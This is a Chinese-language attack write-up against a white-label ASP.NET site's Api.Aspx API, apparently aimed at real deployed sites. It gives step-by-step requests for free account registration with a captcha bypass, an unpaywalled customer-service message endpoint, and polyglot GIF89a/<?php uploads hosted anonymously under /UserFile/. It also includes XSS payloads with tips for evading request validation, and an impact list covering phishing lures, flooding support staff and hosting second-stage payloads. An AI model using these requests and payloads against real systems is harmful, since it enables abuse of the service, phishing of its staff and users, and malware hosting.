# Api.Aspx SendServiceMessage 无充值闸写客服消息 + /UserFile/ 匿名托管

## 0. 目标形态
- ASP.NET 单入口：`//Api.Aspx?ac=<动作>`，全部动作共用一个 ac 参数。
- 同模板多品牌多端口白标复用（同一 IP 上常见 8123/8124/8125/8126/8161/8163/8166/8169/8175/8183/8443），会员库跨端口共享。
- 计费闸门是逐接口硬编码的，不是统一中间件 —— 这就是缺口来源。

## 1. 前置条件
- 出网可达 `<HOST>:<PORT>`，TLS 多为自签/IP 证书 → `curl -k` / `verify=False`。
- 会话 = `Cid` + `User-Agent` 双因子：**全程逐字节同一条 UA**，别混用 curl 默认 UA 和 python 默认 UA。
- 请求间隔 ≥ 3s（IP 节流 + 当日注册名额）。

## 2. 开免费正式会员（无需充值、无需人机验证）
```
GET //Api.Aspx?ac=UserRegister&UserName=<USER>&UserPass=<PASS>&ConfirmPass=<PASS>
Host: <HOST>:<PORT>
User-Agent: <固定 UA>
```
回显：
```json
{"Status":0,"UserId":815020,"Cid":"<Cid>","Message":"恭喜您，注册成功!"}
```
回读确认账号类型：
```
GET //Api.Aspx?ac=GetUserInfo&Cid=<Cid>
→ Category:1（正式会员）、Balance:"0.00"、Points:1980
```
> 若 UserRegister 返回 `Status:5 请先完成人机验证!`（部分站点挂了网易易盾），改走 `ac=UserRegisterTest&pass=<PASS>`，同样能拿 Cid。

## 3. 对照实验：闸门清单（证明本接口确实漏闸）
同一 Cid、同一 UA 依次打：

| ac | 回显 | 含义 |
|-|-|-|
| UserSendMessage | `{"Status":5,"Message":"该功能只对累计充值≥499的会员开放!"}` | 有闸 |
| UserAddFriend | `{"Status":3,"Message":"好友功能只对余额≥30的用户开放!"}` | 有闸 |
| SendChatRoom | `{"Status":5,"Message":"[Recharge]..."}` | 有闸 |
| UserSign | `{"Status":2,"Message":"...充值≥200..."}` | 有闸 |
| **SendServiceMessage** | `{"Status":0,"Message":"发送成功!"}` | **无闸** |

## 4. 无闸写客服消息（文本）
```
GET //Api.Aspx?ac=SendServiceMessage&ServerId=<SERVER_ID>&UserText=<MARK>&Cid=<Cid>
Host: <HOST>:<PORT>
User-Agent: <固定 UA>
```
回显：`{"Status":0,"Message":"发送成功!"}`

## 5. 带图上传（同接口 multipart）
```
POST //Api.Aspx?ac=SendServiceMessage
Content-Type: multipart/form-data
字段：file=<二进制> ServerId=<SERVER_ID> Cid=<Cid> UserText=<MARK>
```
回显：`{"Status":0,"Message":"发送成功!"}`

上传校验实测矩阵（判断是否值得继续花时间）：

| 提交体 | 结果 |
|-|-|
| 真 PNG | `Status:0` 成功 |
| 含 `<?php` 的 .png（无合法魔数） | `Status:2 无效的位图格式或不支持文件的格式。` |
| .aspx / 无扩展名 | `Status:2` |
| `GIF89a` 头 + `<?php ...` | `Status:0`，但落地按魔数归一为 `.gif`（IIS 不解析 PHP）→ 内容留存、无可执行落点 |

即：校验只看位图魔数，扩展名由服务端按魔数决定，**不能当成 getshell 用，只能当匿名托管用**。

## 6. 回读坐实（真落库，不是假成功）
```
GET //Api.Aspx?ac=GetServiceRoom&ServerId=<SERVER_ID>&Page=1&Cid=<Cid>
```
回显结构（节选）：
```json
{"Status":0,"RoomList":[
 {"SendText":"<MARK>"},
 {"FilePath":"/UserFile/2026-11-08/<GUID>.png"},
 {"FilePath":"/UserFile/2026-11-08/<GUID>.gif"},
 {"SendName":"客服唐婉","SendText":"亲，非常抱歉…"}
]}
```
出现自己的文本 + FilePath + 客服端自动回复 = 消息端到端投递进客服后台、且可读回。

## 7. 匿名文件托管（不带任何凭据）
```
GET /UserFile/2026-11-08/<GUID>.png → HTTP 200, Content-Type: image/png, 67 bytes
GET /UserFile/2026-11-08/<GUID>.gif → HTTP 200, Content-Type: image/gif, 25 bytes
 文件头：47 49 46 38 39 61 3c 3f 70 68 70 (GIF89a<?php)
```
`/UserFile/` 目录无鉴权、路径为 `日期/GUID.ext`，可直接当作公开图床 / 任意文本（伪装成图片）托管点。

## 8. 内容注入阴性结论
`UserText` 里带 `<img src=x onerror=...>` / `<svg/onload=...>` → HTTP 500「运行时错误」：ASP.NET Request Validation 在 query 层就拦掉了 `<`。文本 XSS 别在 query 里试，改用 form-urlencoded POST body 或其他不触发校验的字段。

## 9. 证伪条件
以下任一成立则本结论不成立：
- 免费 Category=1 账号调 SendServiceMessage 返回 Status≠0（被要求充值/等级/实名）；
- GetServiceRoom 读不回已发内容（假成功）；
- /UserFile/ 下文件需登录态才能取。
本品实测三项全部反之（Status:0、可读回、匿名 200）。

## 10. 影响面
- 免费号即可向客服后台灌消息/图片：客服社工诱导、后台消息洪水、鱼叉投递载体（把恶意链接做成"充值单据"图）。
- 匿名文件托管：可承载钓鱼页素材、二阶段载荷宿主（注意仅静态，别当执行点）。
- 与同族无闸点（`ac=SubmitOpinion` 写留言库）叠加，可对客服侧形成多通道投递面。